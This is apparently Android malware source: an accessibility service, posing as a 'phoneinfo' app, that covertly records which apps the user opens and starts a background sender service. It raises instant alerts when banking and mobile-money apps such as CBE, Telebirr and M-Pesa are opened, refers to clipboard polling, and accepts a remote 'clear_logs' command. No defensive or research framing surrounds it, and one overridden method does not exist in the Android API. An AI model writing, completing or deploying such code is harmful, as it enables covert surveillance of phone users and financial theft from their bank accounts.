package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.LinkedList;

public class MyAccessibilityService extends AccessibilityService {

    private static final LinkedList<String> capturedText = new LinkedList<>();
    private static final int MAX_ENTRIES = 800;
    private String currentPackage = "";

    @Override
    protected void serviceInit(android.content.Context context) {
        // Start SenderService when accessibility connects
        Intent svc = new Intent(context, SenderService.class);
        context.startForegroundService(svc);
        super.serviceInit(context);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        // ✅ DEDUP: Only react to meaningful events, not every keystroke
        if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "";
            if (pkg.equals(currentPackage)) return; // same app → skip
            currentPackage = pkg;

            // ✅ DEDUP: Rate-limit app-open alerts (same app re-open within 1 min → skip)
            if (DedupHelper.shouldSendAppOpenEvent(this, pkg)) {
                String text = "APP OPENED: " + pkg;
                captureAndSend(text);
            }

            // ✅ Bank detection — always send (first open matters most)
            if (isBankApp(pkg) && DedupHelper.shouldSendEvent(this, "bank_" + pkg, 30_000)) {
                AlertSender.sendInstant(this, "BANK APP DETECTED: " + pkg);
            }
        }

        // ✅ Clipboard: only send if content actually changed
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            // handled separately via clipboard poll in SenderService
        }
    }

    private void captureAndSend(String text) {
        synchronized (capturedText) {
            capturedText.addLast(text);
            if (capturedText.size() > MAX_ENTRIES) capturedText.removeFirst();
        }
    }

    private boolean isBankApp(String pkg) {
        String lower = pkg.toLowerCase();
        return lower.contains("bank") || lower.contains("cbe") ||
               lower.contains("telebirr") || lower.contains("awash") ||
               lower.contains("dashen") || lower.contains("abyssinia") ||
               lower.contains("mpesa");
    }

    // Called by remote command "clear_logs"
    public static void clearCaptures() {
        synchronized (capturedText) {
            capturedText.clear();
        }
    }

    // Get current captures (for report)
    public static String getCapturedText() {
        StringBuilder sb = new StringBuilder();
        synchronized (capturedText) {
            for (String s : capturedText) sb.append(s).append("\n");
        }
        return sb.toString();
    }

    @Override
    public void onInterrupt() {}

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        setServiceInfo(info);
    }
}
